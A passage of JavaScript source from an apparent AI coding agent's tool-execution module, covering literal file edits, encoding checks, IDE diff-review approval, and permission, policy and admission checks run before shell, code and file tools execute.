  if (current.length > 0) args.push(current);
  return args;
}

/**
 * Literal string edit shared by the edit_file preview + execution paths.
 * Uses split/join so `old_string` and `new_string` are treated as LITERAL text
 * (no regex / `$&` / `$1` pattern interpretation — a plain `String.replace`
 * with a string pattern still expands `$` sequences in the replacement).
 * Returns the occurrence count so the caller can require a UNIQUE match
 * (Claude-Code Edit parity): replacing the first of several identical strings
 * silently edits the wrong place.
 *
 * @returns {{ count:number, newContent:string }}
 */
function applyLiteralEdit(content, oldStr, newStr, replaceAll) {
  const parts = content.split(oldStr);
  const count = parts.length - 1;
  if (count === 0) return { count: 0, newContent: content };
  const newContent = replaceAll
    ? parts.join(newStr)
    : parts[0] + newStr + parts.slice(1).join(oldStr); // first occurrence only
  return { count, newContent };
}

// An unmarked UTF-16LE file can consist entirely of valid ASCII bytes. Keep
// the observed interpretation for that version alongside edit freshness.
const utf16ReadVersions = new Map();

function observeReadEncoding(filePath, result) {
  if (result?.error || !result?.fileVersion || !result.encoding) return;
  if (result.encoding === "utf16le") {
    utf16ReadVersions.set(filePath, result.fileVersion);
  } else {
    utf16ReadVersions.delete(filePath);
  }
}

function verifyTextMutation(filePath) {
  const stat = fs.statSync(filePath);
  if (!stat.isFile()) {
    return { error: "Text writes require an ordinary file." };
  }
  if (utf16ReadVersions.get(filePath) === textFileVersion(stat)) {
    return {
      code: "CC_EDIT_UTF16_READ_ONLY",
      error:
        "UTF-16LE is read-only. Save a UTF-8 copy before editing or overwriting this file.",
    };
  }
  return null;
}

// A whole-file write does not otherwise read the destination. Check its
// signature without loading a potentially multi-gigabyte file into memory.
function checkOverwriteEncoding(filePath) {
  const denied = verifyTextMutation(filePath);
  if (denied) return denied;
  const descriptor = fs.openSync(
    filePath,
    fs.constants.O_RDONLY | (fs.constants.O_NONBLOCK || 0),
  );
  try {
    const buffer = Buffer.allocUnsafe(65536);
    const count = fs.readSync(descriptor, buffer, 0, buffer.length, 0);
    const bytes = buffer.subarray(0, count);
    textFileDecoder(bytes, "utf8").decode(
      bytes,
      count < fs.fstatSync(descriptor).size,
    );
    return null;
  } catch (error) {
    if (error.code !== "CC_TEXT_FILE_ENCODING") throw error;
    return {
      code: "CC_EDIT_INVALID_UTF8",
      error:
        "Text overwrites require UTF-8. Save a UTF-8 copy before editing this file.",
    };
  } finally {
    fs.closeSync(descriptor);
  }
}

// Edits derive their output from the entire existing file. A replacement
// decoder would silently rewrite unrelated legacy or malformed bytes.
function readUtf8ForEdit(filePath) {
  const denied = verifyTextMutation(filePath);
  if (denied) return denied;
  const bytes = fs.readFileSync(filePath);
  if (!isUtf8(bytes) || bytes.includes(0)) {
    return {
      error: "File is not valid UTF-8; text edits require valid UTF-8 bytes.",
      code: "CC_EDIT_INVALID_UTF8",
    };
  }
  // Buffer decoding preserves a valid UTF-8 BOM and literal U+FFFD characters.
  return { content: bytes.toString("utf8") };
}

/**
 * Compute the content an edit tool WOULD write, without writing it — the
 * left/right sides for an IDE diff review. Mirrors the corresponding
 * executeToolInner cases exactly (write/edit/delete/move; hashed edits use the
 * same pure replaceByHash). Returns an explicit operation plus the left/right
 * text and optional rename destination, or null when the proposal cannot be
 * computed — the caller then falls back to normal confirmation so the tool can
 * produce its own diagnostics.
 */
export function computeProposedEdit(name, args = {}, cwd = process.cwd()) {
  try {
    if (!args.path) return null;
    const filePath = path.resolve(cwd, args.path);
    if (name === "write_file") {
      if (typeof args.content !== "string") return null;
      const exists = fs.existsSync(filePath);
      const decoded = exists ? readUtf8ForEdit(filePath) : { content: "" };
      if (decoded.error) return null;
      const originalText = decoded.content;
      return {
        filePath,
        newContent: args.content,
        originalText,
        operation: exists ? "modify" : "create",
      };
    }
    if (name === "delete_file") {
      if (!fs.existsSync(filePath) || fs.statSync(filePath).isDirectory()) {
        return null;
      }
      const originalText = fs.readFileSync(filePath, "utf8");
      return {
        filePath,
        newContent: "",
        originalText,
        operation: "delete",
      };
    }
    if (name === "move_file") {
      if (
        !args.target_path ||
        !fs.existsSync(filePath) ||
        fs.statSync(filePath).isDirectory()
      ) {
        return null;
      }
      const targetPath = path.resolve(cwd, args.target_path);
      if (targetPath === filePath || fs.existsSync(targetPath)) return null;
      const targetDir = path.dirname(targetPath);
      if (!fs.existsSync(targetDir) || !fs.statSync(targetDir).isDirectory()) {
        return null;
      }
      const originalText = fs.readFileSync(filePath, "utf8");
      return {
        filePath,
        targetPath,
        newContent: originalText,
        originalText,
        operation: "rename",
      };
    }
    if (name === "edit_file") {
      if (!fs.existsSync(filePath)) return null;
      const decoded = readUtf8ForEdit(filePath);
      if (decoded.error) return null;
      const content = decoded.content;
      if (
        typeof args.old_string !== "string" ||
        args.old_string === "" ||
        typeof args.new_string !== "string"
      ) {
        return null;
      }
      const replaceAll = args.replace_all === true;
      const { count, newContent } = applyLiteralEdit(
        content,
        args.old_string,
        args.new_string,
        replaceAll,
      );
      // No match, or a non-unique match without replace_all → the edit will be
      // rejected, so show no (misleading) diff and let the tool report it.
      if (count === 0 || (count > 1 && !replaceAll)) return null;
      return {
        filePath,
        newContent,
        originalText: content,
        operation: "modify",
      };
    }
    if (name === "edit_file_hashed") {
      if (!fs.existsSync(filePath)) return null;
      if (!args.anchor_hash || typeof args.new_line !== "string") return null;
      const decoded = readUtf8ForEdit(filePath);
      if (decoded.error) return null;
      const original = decoded.content;
      const result = replaceByHash(original, {
        anchorHash: args.anchor_hash,
        expectedLine: args.expected_line,
        newLine: args.new_line,
      });
      if (!result.success) return null;
      return {
        filePath,
        newContent: result.content,
        originalText: original,
        operation: "modify",
      };
    }
  } catch {
    // unreadable file etc. → no proposal, normal path handles it
  }
  return null;
}

/**
 * Shared IDE-diff approval routing for an `ask` decision about a file edit
 * (used by BOTH the settings-rules ask and the PreToolUse-hook ask). Returns
 *   { outcome:"accepted", result }  — the IDE wrote the file; the caller MUST
 *                                     return `result` and skip execution
 *   { outcome:"rejected", result }  — deny with `result`, file untouched
 *   { outcome:"terminal-fallback", proposal }
 *                                   — terminal confirmation uses the same base.
 *   null                            — no applicable IDE proposal.
 */
async function tryIdeDiffApprovalForEdit(
  name,
  args,
  context,
  cwd,
  { rule, source } = {},
) {
  if (!IDE_DIFF_EDIT_TOOLS.has(name)) return null;
  if (typeof context.permissionConfirm !== "function") return null; // interactive only
  const hostMcpClient = context.mcpHostClient || context.mcpClient;
  if (!hostMcpClient || !context.externalToolExecutors) return null;
  try {
    const {
      ideDiffApprovalEnabled,
      hasIdeOpenDiff,
      requestIdeDiffApproval,
      formatReviewComments,
      summarizeUserAmendments,
    } = await import("../lib/ide-context.js");
    const mcpLike = {
      mcpClient: hostMcpClient,
      externalToolExecutors: context.externalToolExecutors,
    };
    if (!ideDiffApprovalEnabled() || !hasIdeOpenDiff(mcpLike)) return null;
    const proposal = computeProposedEdit(name, args, cwd);
    if (!proposal) return null;
    const verdict = await requestIdeDiffApproval(mcpLike, {
      path: proposal.filePath,
      modifiedText: proposal.newContent,
      originalText: proposal.originalText,
      title: `cc agent: ${name} ${path.basename(proposal.filePath)}`,
      operation: proposal.operation,
      targetPath: proposal.targetPath,
      sessionId: context.sessionId || null,
      turnId: context.turnId || null,
      toolUseId: context.toolCallId || null,
    });
    if (verdict?.outcome === "accepted") {
      // When the reviewer amended the proposal in the diff before accepting,
      // hand the agent the actual -/+ delta — not just a flag — so its model
      // of the file matches what was really written (gap #4: the agent
      // perceives the user's edits).
      const amendments =
        verdict.finalText != null && verdict.finalText !== proposal.newContent
          ? summarizeUserAmendments(proposal.newContent, verdict.finalText)
          : null;
      return {
        outcome: "accepted",
        result: attachDiffReviewAudit(
          {
            success: true,
            path: proposal.filePath,
            operation: proposal.operation,
            ...(proposal.targetPath ? { targetPath: proposal.targetPath } : {}),
            appliedVia: "ide-diff",
            ...(amendments
              ? { userEdited: true, userAmendments: amendments }
              : {}),
            policy: { decision: "allow", rule, via: "ide-diff" },
          },
          verdict.audit,
        ),
      };
    }
    if (verdict?.outcome === "rejected") {
      return {
        outcome: "rejected",
        result: attachDiffReviewAudit(
          verdict.stale
            ? staleEditReviewResult()
            : {
                error: `[Permission] "${name}" was rejected in the IDE diff review (${source}: ${rule}).`,
                policy: { decision: "deny", rule, via: "ide-diff" },
              },
          verdict.audit,
        ),
      };
    }
    if (verdict?.outcome === "changes-requested") {
      // The reviewer annotated the diff instead of accepting/rejecting: the
      // file is untouched and the notes flow back as the tool result, so the
      // agent revises and re-proposes (Claude-Code inline-review parity).
      const feedback =
        formatReviewComments(verdict.comments, { path: proposal.filePath }) ||
        "The user requested changes in the IDE diff review (no specific notes).";
      return {
        outcome: "changes-requested",
        result: attachDiffReviewAudit(
          {
            error:
              `[IDE review] "${name}" was NOT applied — the user requested changes:\n` +
              `${feedback}\n` +
              "Revise the edit to address this feedback, then propose it again.",
            policy: { decision: "deny", rule, via: "ide-diff-review" },
            reviewComments: verdict.comments,
          },
          verdict.audit,
        ),
      };
    }
    return { outcome: "terminal-fallback", proposal };
  } catch (_err) {
    // diff-approval routing is best-effort — fall back to the normal confirm
  }
  return null;
}

function reviewProposalIsCurrent(proposal, name, args, cwd) {
  if (!proposal) return true;
  const current = computeProposedEdit(name, args, cwd);
  return (
    current &&
    Object.entries(proposal).every(([key, value]) => current[key] === value)
  );
}

function staleEditReviewResult() {
  return {
    error:
      "The file changed during review. Read the current content and request a fresh review before editing.",
    code: "CC_IDE_DIFF_STALE",
    policy: { decision: "blocked", via: "ide-diff-review" },
  };
}

/**
 * Keep the audit available to stream/WS ledger consumers without serializing
 * it into the model-facing tool result (which would waste context tokens).
 */
function attachDiffReviewAudit(result, audit) {
  if (!result || typeof result !== "object" || !audit) return result;
  Object.defineProperty(result, "_diffReviewAudit", {
    value: audit,
    enumerable: false,
    configurable: true,
  });
  return result;
}

const RUN_CODE_ARGUMENT_KEYS = new Set([
  "language",
  "code",
  "timeout",
  "persist",
]);

function snapshotRunCodeExecutionArgs(args) {
  if (
    !args ||
    typeof args !== "object" ||
    Array.isArray(args) ||
    isProxy(args)
  ) {
    throw new TypeError("run_code arguments must be a plain data object");
  }
  const descriptors = Object.getOwnPropertyDescriptors(args);
  for (const key of Reflect.ownKeys(descriptors)) {
    if (typeof key !== "string" || !RUN_CODE_ARGUMENT_KEYS.has(key)) {
      throw new TypeError(`run_code contains unsupported field ${String(key)}`);
    }
    if (!Object.hasOwn(descriptors[key], "value")) {
      throw new TypeError(`run_code field ${key} must be a data property`);
    }
  }
  const language = descriptors.language?.value;
  const code = descriptors.code?.value;
  if (typeof language !== "string" || !language) {
    throw new TypeError("run_code language must be a non-empty string");
  }
  if (typeof code !== "string") {
    throw new TypeError("run_code code must be a string");
  }
  const snapshot = { language, code };
  if (descriptors.timeout) {
    const timeout = descriptors.timeout.value;
    if (typeof timeout !== "number" || !Number.isFinite(timeout)) {
      throw new TypeError("run_code timeout must be a finite number");
    }
    snapshot.timeout = timeout;
  }
  if (descriptors.persist) {
    const persist = descriptors.persist.value;
    if (typeof persist !== "boolean") {
      throw new TypeError("run_code persist must be a boolean");
    }
    snapshot.persist = persist;
  }
  return Object.freeze(snapshot);
}

function runCodeApprovalDescriptor(args, cwd) {
  return Object.freeze({
    language: args.language,
    codeSha256: createHash("sha256").update(args.code, "utf8").digest("hex"),
    codeBytes: Buffer.byteLength(args.code, "utf8"),
    timeout: Math.min(Math.max(args.timeout || 60, 1), 300),
    persist: args.persist === true,
    cwd,
  });
}

function canonicalPolicyAuthorityData(value, state = null, depth = 0) {
  const budget = state || { nodes: 0, seen: new WeakSet() };
  budget.nodes += 1;
  if (budget.nodes > 4096 || depth > 12) {
    throw new TypeError("policy authority exceeds canonical bounds");
  }
  if (value === null) return "null";
  if (value === undefined) return '"$undefined"';
  if (typeof value === "string" || typeof value === "boolean") {
    return JSON.stringify(value);
  }
  if (typeof value === "number") {
    if (!Number.isFinite(value)) {
      throw new TypeError("policy authority contains a non-finite number");
    }
    return JSON.stringify(value);
  }
  if (typeof value !== "object" || isProxy(value)) {
    throw new TypeError("policy authority must contain data objects only");
  }
  if (budget.seen.has(value)) {
    throw new TypeError("policy authority must not contain cycles");
  }
  budget.seen.add(value);
  try {
    const descriptors = Object.getOwnPropertyDescriptors(value);
    const keys = Reflect.ownKeys(descriptors);
    if (keys.some((key) => typeof key !== "string") || keys.length > 512) {
      throw new TypeError("policy authority contains invalid keys");
    }
    if (Array.isArray(value)) {
      const length = descriptors.length?.value;
      if (!Number.isSafeInteger(length) || length < 0 || length > 512) {
        throw new TypeError("policy authority array exceeds bounds");
      }
      const entries = [];
      for (let index = 0; index < length; index += 1) {
        const descriptor = descriptors[String(index)];
        if (!descriptor || !Object.hasOwn(descriptor, "value")) {
          throw new TypeError("policy authority arrays must be dense data");
        }
        entries.push(
          canonicalPolicyAuthorityData(descriptor.value, budget, depth + 1),
        );
      }
      const allowedKeys = new Set([
        "length",
        ...Array.from({ length }, (_, index) => String(index)),
      ]);
      if (keys.some((key) => !allowedKeys.has(key))) {
        throw new TypeError("policy authority arrays contain extra fields");
      }
      return `[${entries.join(",")}]`;
    }
    const prototype = Object.getPrototypeOf(value);
    if (prototype !== Object.prototype && prototype !== null) {
      throw new TypeError("policy authority must contain plain objects");
    }
    return `{${keys
      .sort()
      .map((key) => {
        const descriptor = descriptors[key];
        if (!Object.hasOwn(descriptor, "value")) {
          throw new TypeError("policy authority accessors are not allowed");
        }
        return `${JSON.stringify(key)}:${canonicalPolicyAuthorityData(
          descriptor.value,
          budget,
          depth + 1,
        )}`;
      })
      .join(",")}}`;
  } finally {
    budget.seen.delete(value);
  }
}

function digestPolicyAuthority(projection) {
  return createHash("sha256")
    .update("chainlesschain.shell-policy-authority.v1\0", "utf8")
    .update(canonicalPolicyAuthorityData(projection), "utf8")
    .digest("hex");
}

function validatePermissionRuleset(rules) {
  if (!rules) return null;
  if (typeof rules !== "object" || Array.isArray(rules)) {
    throw new TypeError(
      "permission authority provider returned an invalid ruleset",
    );
  }
  const normalized = {};
  for (const key of ["allow", "ask", "deny"]) {
    const value = rules[key];
    if (value !== undefined && !Array.isArray(value)) {
      throw new TypeError(
        "permission authority provider returned an invalid ruleset",
      );
    }
    normalized[key] = value ? [...value] : [];
  }
  return normalized;
}

function projectPermissionAuthority({ authority, rules, tool, args, cwd }) {
  const verdict = rules
    ? evaluatePermissionRules({ tool, args, cwd, rules })
    : { decision: null, rule: null };
  const source = verdict.rule
    ? authority?.sources?.[`${verdict.decision}:${verdict.rule}`] || null
    : null;
  const scopedRule = source?.startsWith("scoped:")
    ? authority?.scoped?.rules?.find(
        (record) =>
          record.status === "active" && `scoped:${record.id}` === source,
      ) || null
    : null;
  return {
    rules: rules || null,
    sources: authority?.sources || null,
    scoped: authority?.scoped || null,
    version: authority?.version || authority?.policyVersion || null,
    revision: authority?.revision ?? null,
    settingsRevision: authority?.settingsRevision || null,
    persistentSettingsRevision: authority?.persistentSettingsRevision || null,
    headHash: authority?.headHash || null,
    verdict: {
      decision: verdict.decision || null,
      rule: verdict.rule || null,
      source,
      scopedRule: scopedRule
        ? {
            id: scopedRule.id || null,
            revision: scopedRule.revision ?? null,
            expiresAt: scopedRule.expiresAt ?? null,
            status: scopedRule.status || null,
          }
        : null,
    },
  };
}

function selectedHostToolPolicy(hostAuthority, tool) {
  const policies = hostAuthority?.tools || hostAuthority?.toolPolicies || null;
  return policies && typeof policies === "object"
    ? policies[tool] || null
    : null;
}

function snapshotPlanToolAuthority(planManager, tool, args) {
  const active = planManager?.isActive?.() === true;
  return {
    revision:
      Number.isSafeInteger(planManager?.revision) && planManager.revision >= 0
        ? planManager.revision
        : null,
    active,
    executionLockActive: planManager?.executionLock != null,
    toolAllowed:
      !active || (tool === "git" && isReadOnlyGitCommand(args?.command))
        ? true
        : planManager?.isToolAllowed?.(tool, { recordBlocked: false }) === true,
  };
}

function snapshotEffectiveToolSetAuthority(effectiveAllowedToolNames, tool) {
  const enforced = Array.isArray(effectiveAllowedToolNames);
  return {
    enforced,
    allowed: !enforced || effectiveAllowedToolNames.includes(tool),
  };
}

function evaluateSelectedToolAdmissionAuthority({
  admission,
  tool,
  runtimeDescriptor,
  localToolDescriptor,
  hostManagedToolPolicy,
}) {
  if (admission?.enforce !== true) {
    return {
      override: {},
      decision: null,
      projection: { enforce: false },
    };
  }
  const override =
    admission.tools && typeof admission.tools === "object"
      ? admission.tools[tool] || {}
      : {};
  const tier =
    override.tier ||
    runtimeDescriptor?.tier ||
    getCodingAgentToolPolicy(tool)?.tier ||
    (localToolDescriptor ? "extension" : "mvp");
  const inputs = {
    capabilityGranted:
      override.capabilityGranted ?? admission.capabilityGranted,
    policyAllowed:
      override.policyAllowed ??
      (hostManagedToolPolicy
        ? (hostManagedToolPolicy?.tools ||
            hostManagedToolPolicy?.toolPolicies ||
            {})[tool]?.allowed !== false
        : admission.policyAllowed),
    permissionGranted:
      override.permissionGranted ?? admission.permissionGranted,
    budgetOk: override.budgetOk ?? admission.budgetOk,
    uiSupported: override.uiSupported ?? admission.uiSupported,
  };
  const decision = admitTool({ tool, tier, ...inputs });
  return {
    override,
    decision,
    projection: {
      enforce: true,
      tier: decision.tier,
      capabilityGranted: inputs.capabilityGranted === true,
      policyAllowed: inputs.policyAllowed === true,
      permissionGranted: inputs.permissionGranted === true,
      budgetOk: inputs.budgetOk === true,
      uiSupported: inputs.uiSupported === true,
      admitted: decision.admitted === true,
      unmet: [...decision.unmet],
    },
  };
}

function snapshotApprovalPolicyAuthority(approvalGate, sessionId) {
  if (!approvalGate) return null;
  const snapshot = approvalGate.getAuthorizationPolicySnapshot?.(sessionId);
  if (snapshot && typeof snapshot.then === "function") {
    throw new TypeError("approval policy snapshot must be synchronous");
  }
  if (snapshot) {
    return {
      ...snapshot,
      permissionProfileDigest:
        snapshot.permissionProfileDigest || permissionProfileDigest(snapshot),
    };
  }
  const legacy = {
    schema: "chainlesschain.approval-policy-authority/v1",
    kind: "legacy-gate",
    sessionId: sessionId ? String(sessionId) : null,
    policy: approvalGate.getSessionPolicy?.(sessionId) || null,
    hasAuthorizationConsumer:
      approvalGate.hasAuthorizationConsumer?.() === true,
  };
  return {
    ...legacy,
    permissionProfileDigest: permissionProfileDigest(legacy),
  };
}

/**
 * Execute a single tool call with plan-mode filtering and hook pipeline.
 *
 * @param {string} name - tool name
 * @param {object} args - tool arguments
 * @param {object} [context] - optional context
 * @param {object} [context.hookDb] - DB for hooks
 * @param {CLISkillLoader} [context.skillLoader] - skill loader instance
 * @param {string} [context.cwd] - working directory override
 * @returns {Promise<object>} tool result
 */
export async function executeTool(name, args, context = {}) {
  requireUnscopedToolExecution();
  const liveExecutionContext = context;
  try {
    const executionPolicy = captureAgentExecutionPolicy(context);
    context = {
      ...context,
      ...executionPolicy,
    };
    if (
      context.unattendedActionPolicy?.unattended === true &&
      ["schedule", "git", "spawn_sub_agent"].includes(name)
    ) {
      args = snapshotMcpJsonRpcInput(args || {});
    }
  } catch (error) {
    return {
      error:
        error.code === "CC_UNATTENDED_POLICY_INVALID"
          ? "[Unattended Action] Invalid policy; tool execution was blocked."
          : "[Execution Policy] Invalid startup policy; tool execution was blocked.",
      policy: {
        decision: "deny",
        via:
          error.code === "CC_UNATTENDED_POLICY_INVALID"
            ? "unattended-action-policy"
            : "agent-execution-policy",
        code: error.code,
      },
    };
  }
  let hostPolicyAuthority = null;
  let entryHostPolicySnapshot = null;
  try {
    hostPolicyAuthority = captureHostToolPolicyAuthority(
      context.hostManagedToolPolicyAuthority,
    );
    if (hostPolicyAuthority) {
      // Every call samples the same live owner before the first async boundary.
      // Decisions and their later revalidation use this immutable policy.
      entryHostPolicySnapshot = hostPolicyAuthority.getSnapshot();
      context = {
        ...context,
        hostManagedToolPolicy: entryHostPolicySnapshot.policy,
      };
    }
  } catch (error) {
    return {
      error:
        "[Host Policy] Tool policy authority is unavailable; execution was blocked.",
      policy: {
        decision: "blocked",
        via: "host-policy-authority",
        code: error.code,
      },
    };
  }
  function assertHostPolicyRevision() {
    if (!hostPolicyAuthority) return;
    if (
      liveExecutionContext.hostManagedToolPolicyAuthority !==
        hostPolicyAuthority ||
      hostPolicyAuthority.getSnapshot() !== entryHostPolicySnapshot
    ) {
      const error = new Error(
        "Host tool policy authority changed after admission",
      );
      error.code =
        name === "run_shell"
          ? "CC_SHELL_POLICY_AUTHORITY_CHANGED"
          : "CC_HOST_TOOL_POLICY_AUTHORITY_CHANGED";
      throw error;
    }
  }
  let settingsPermissionAuthority = null;
  let entrySettingsPermissionRevision = null;
  try {
    const providerAuthority = permissionRulesProviderAuthority(
      context.permissionRulesProvider,
    );
    providerAuthority?.assertWorkspace?.(context.cwd || process.cwd());
    providerAuthority?.assertWritableRoots?.([
      ...workspaceRootsFor(
        path.resolve(context.cwd || process.cwd()),
        context.additionalDirectories,
      ),
      ...(context.sandbox?.policy?.allowWrite || []),
    ]);
    if (name === "run_shell") {
      settingsPermissionAuthority = providerAuthority;
      entrySettingsPermissionRevision =
        settingsPermissionAuthority?.getSnapshot() || null;
    }
  } catch (error) {
    return {
      error:
        "[Permission Authority] Settings authority is unavailable; execution was blocked.",
      policy: {
        decision: "blocked",
        via: "permission-authority-load",
        code: error.code,
      },
    };
  }
  function settingsPermissionRevocation(cause) {
    const error = new Error(
      "Settings permission authority became unavailable after admission",
      { cause },
    );
    error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
    return error;
  }
  function assertSettingsPermissionRevision() {
    if (!settingsPermissionAuthority) return;
    let currentRevision;
    try {
      settingsPermissionAuthority.assertWorkspace?.(cwd);
      settingsPermissionAuthority.assertWritableRoots?.([
        ...workspaceRootsFor(cwd, context.additionalDirectories),
        ...(context.sandbox?.policy?.allowWrite || []),
      ]);
      currentRevision = settingsPermissionAuthority.getSnapshot();
    } catch (cause) {
      // A concurrent durable writer can expose its guard/prepared state. Once
      // admitted, losing the ready snapshot revokes that admission immediately;
      // do not wait for commit or let the lower-level load error change the
      // shell revocation contract. Initial admission retains its load errors.
      throw settingsPermissionRevocation(cause);
    }
    if (
      permissionRulesProviderAuthority(
        liveExecutionContext.permissionRulesProvider,
      ) !== settingsPermissionAuthority ||
      currentRevision !== entrySettingsPermissionRevision
    ) {
      const error = new Error(
        "Settings permission authority changed after admission",
      );
      error.code = "CC_SHELL_POLICY_AUTHORITY_CHANGED";
      throw error;
    }
  }
  let admittedApprovalGate = null;
  let admittedApprovalPolicyDigest = null;
  let entryPlanManager = null;
  let entryPlanPolicyDigest = null;
  // run_shell can cross several asynchronous permission/hook boundaries before
  // reaching executeToolInner. Capture its declared tuple and working directory
  // before any of them so an in-process caller cannot swap the approved command
  // or reinterpret a relative cwd after process.chdir().
  let shellAuthorityCwd = null;
  let shellAuthorityWorkspaceCwd = null;
  let runCodeAuthorityCwd = null;
  if (name === "run_shell") {
    try {
      const entryProcessCwd = process.cwd();
      const declared = snapshotShellExecutionArgs(args);
      const contextCwd =
        context.cwd === undefined || context.cwd === null
          ? entryProcessCwd
          : context.cwd;
      if (typeof contextCwd !== "string" || !contextCwd) {
        throw new TypeError("run_shell context cwd must be a non-empty string");
      }
      if (
        declared.cwd !== undefined &&
        (typeof declared.cwd !== "string" || !declared.cwd)
      ) {
        throw new TypeError("run_shell cwd must be a non-empty string");
      }
      shellAuthorityWorkspaceCwd = fs.realpathSync.native(
        path.resolve(entryProcessCwd, contextCwd),
      );
      if (!fs.statSync(shellAuthorityWorkspaceCwd).isDirectory()) {
        throw new Error("run_shell context cwd is not a directory");
      }
      const requestedCwd = path.resolve(
        shellAuthorityWorkspaceCwd,
        declared.cwd || ".",
      );
      shellAuthorityCwd = fs.realpathSync.native(requestedCwd);
      if (!fs.statSync(shellAuthorityCwd).isDirectory()) {
        throw new Error("run_shell cwd is not a directory");
      }
      args = snapshotShellExecutionArgs({
        ...declared,
        cwd: shellAuthorityCwd,
      });
    } catch (error) {
      return {
        error: `[Shell Dispatch] ${error?.message || "invalid execution arguments"}`,
        policy: {
          decision: "blocked",
          via: "shell-execution-snapshot",
          code: "CC_SHELL_EXECUTION_SNAPSHOT_INVALID",
        },
      };
    }
  }
  if (name === "run_shell") {
    try {
      admittedApprovalGate = context.approvalGate || null;
      admittedApprovalPolicyDigest = digestPolicyAuthority(
        snapshotApprovalPolicyAuthority(
          admittedApprovalGate,
          context.sessionId || null,
        ),
      );
      entryPlanManager = context.planManager || getPlanModeManager();
      entryPlanPolicyDigest = digestPolicyAuthority(
        snapshotPlanToolAuthority(entryPlanManager, name, args),
      );
    } catch (error) {
      return {
        error:
          "[Shell Dispatch] The initial shell policy authority could not be bound. No command side effect was started.",
        policy: {
          decision: "blocked",
          via: "shell-policy-authority",
          code: error?.code || "CC_SHELL_POLICY_AUTHORITY_UNAVAILABLE",
        },
      };
    }
  }
  if (name === "run_code") {
    try {
      const entryProcessCwd = process.cwd();
      args = snapshotRunCodeExecutionArgs(args);
      const contextCwd =
        context.cwd === undefined || context.cwd === null
          ? entryProcessCwd
          : context.cwd;
      if (typeof contextCwd !== "string" || !contextCwd) {
        throw new TypeError("run_code context cwd must be a non-empty string");
      }
      runCodeAuthorityCwd = fs.realpathSync.native(
        path.resolve(entryProcessCwd, contextCwd),
      );
      if (!fs.statSync(runCodeAuthorityCwd).isDirectory()) {
        throw new Error("run_code cwd is not a directory");
      }
    } catch (error) {
      return {
        error: `[Run Code Dispatch] ${error?.message || "invalid execution arguments"}`,
        policy: {
          decision: "blocked",
          via: "run-code-execution-snapshot",
          code: "CC_RUN_CODE_EXECUTION_SNAPSHOT_INVALID",
        },
      };
    }
  }
  const hookDb = context.hookDb || null;
  const skillLoader =
    context.skillLoader ||
    (context.skillRuntimeAdmission || context.skillRuntimeAdmissionRequired
      ? new CLISkillLoader(captureSkillRuntimeDependencies(context))
      : _defaultSkillLoader);
  // Keep the authority-bearing workspace root distinct from the command's
  // requested cwd. A command may run in a nested directory, but Plugin policy
  // discovery and strong-sandbox issuance must remain anchored to the host
  // workspace that admitted the tool call.
  const cwd =
    shellAuthorityWorkspaceCwd ||
    runCodeAuthorityCwd ||
    context.cwd ||
    process.cwd();
  const planManager = context.planManager || getPlanModeManager();
  // The provider receives a filtered schema, but an untrusted/buggy model can
  // still emit an arbitrary tool_call. Reuse the same pure preflight that the
  // outer loop runs before checkpoints or execution events.
  const authorityDenial = preflightToolExecutionAuthority(name, args, {
    ...context,
    cwd,
    planManager,
  });
  if (authorityDenial) return authorityDenial;
  let admittedEffectiveToolSetDigest = null;
  if (name === "run_shell") {
    try {
      admittedEffectiveToolSetDigest = digestPolicyAuthority(
        snapshotEffectiveToolSetAuthority(
          context.effectiveAllowedToolNames,
          name,
        ),
      );
    } catch (error) {
      return {
        error:
          "[Shell Dispatch] The effective tool capability ceiling could not be bound. No command side effect was started.",
        policy: {
          decision: "blocked",
          via: "shell-policy-authority",
          code: error?.code || "CC_SHELL_POLICY_AUTHORITY_UNAVAILABLE",
        },
      };
    }
  }
  const localToolDescriptor =
    context.externalToolDescriptors &&
    typeof context.externalToolDescriptors === "object"
      ? context.externalToolDescriptors[name] || null
      : null;
  const localToolExecutor =
    context.externalToolExecutors &&
    typeof context.externalToolExecutors === "object"
      ? context.externalToolExecutors[name] || null
      : null;
  // Bind MCP arguments to one strict immutable JSON snapshot before any
  // asynchronous permission or Hook boundary. This prevents accessors,
  // functions, or later caller mutation from changing the request that was
  // approved, recorded in the ledger, and sent over the wire.
  if (localToolExecutor?.kind === "mcp") {
    try {
      args = snapshotMcpJsonRpcInput(args || {});
    } catch (error) {
      return {
        error:
          "MCP tool blocked because its input is not strict immutable JSON data",
        policy: {
          decision: "blocked",
          via: "mcp-wire-input",
          code: safeMcpErrorCode(error, "CC_MCP_WIRE_INPUT_INVALID"),
        },
      };
    }
  }
  const runtimeDescriptor =
    getRuntimeToolDescriptor(name) || localToolDescriptor;
  if (context.unattendedActionPolicy?.unattended === true) {
    const verdict = evaluateUnattendedToolAction(
      name,
      args,
      context.unattendedActionPolicy,
      {
        external: Boolean(localToolExecutor),
      },
    );
    if (!verdict.allow)
      return {
        error: `[Unattended Action] ${verdict.reason}; tool was not run.`,
        unattendedAction: verdict,
        policy: { decision: "deny", via: "unattended-action-policy" },
      };
  }
  let admittedToolAdmissionDigest = null;
  let toolAdmissionEvaluation;
  try {
    toolAdmissionEvaluation = evaluateSelectedToolAdmissionAuthority({
      admission: context.toolAdmission,
      tool: name,
      runtimeDescriptor,
      localToolDescriptor,
      hostManagedToolPolicy: context.hostManagedToolPolicy,
    });
    if (name === "run_shell") {
      admittedToolAdmissionDigest = digestPolicyAuthority(
        toolAdmissionEvaluation.projection,
      );
    }
  } catch (error) {
    return {
      error:
        "[Tool Admission] The selected tool authority could not be bound. No tool side effect was started.",
      policy: {
        decision: "blocked",
        via: "tool-admission",
        code: error?.code || "CC_TOOL_ADMISSION_AUTHORITY_UNAVAILABLE",
      },
    };
  }
  if (toolAdmissionEvaluation.decision) {
    const { override, decision } = toolAdmissionEvaluation;
    const attribution = buildToolAttribution({
      tool: name,
      source:
        override.source ||
        runtimeDescriptor?.source ||
        localToolDescriptor?.source ||
        context.toolAdmission?.source ||
        null,
      version: override.version || runtimeDescriptor?.version || null,
      scope: override.scope || localToolDescriptor?.scope || null,
      callId: context.toolCallId || null,
      decision,
    });
    if (!decision.admitted) {
      return {
        error: `[Tool Admission] Tool "${name}" was not admitted: ${decision.unmet.join(", ")}.`,
        toolAttribution: attribution,
        policy: { decision: "blocked", via: "tool-admission" },
      };
    }
    context = { ...context, toolAttribution: attribution };
  }

  // Built-in file tools are confined to the declared workspace roots even
  // when no process sandbox is enabled. Resolve existing targets (and the
  // nearest existing parent for creates) through symlinks/junctions before any
  // permission hook, IDE preview, credential check, or filesystem operation
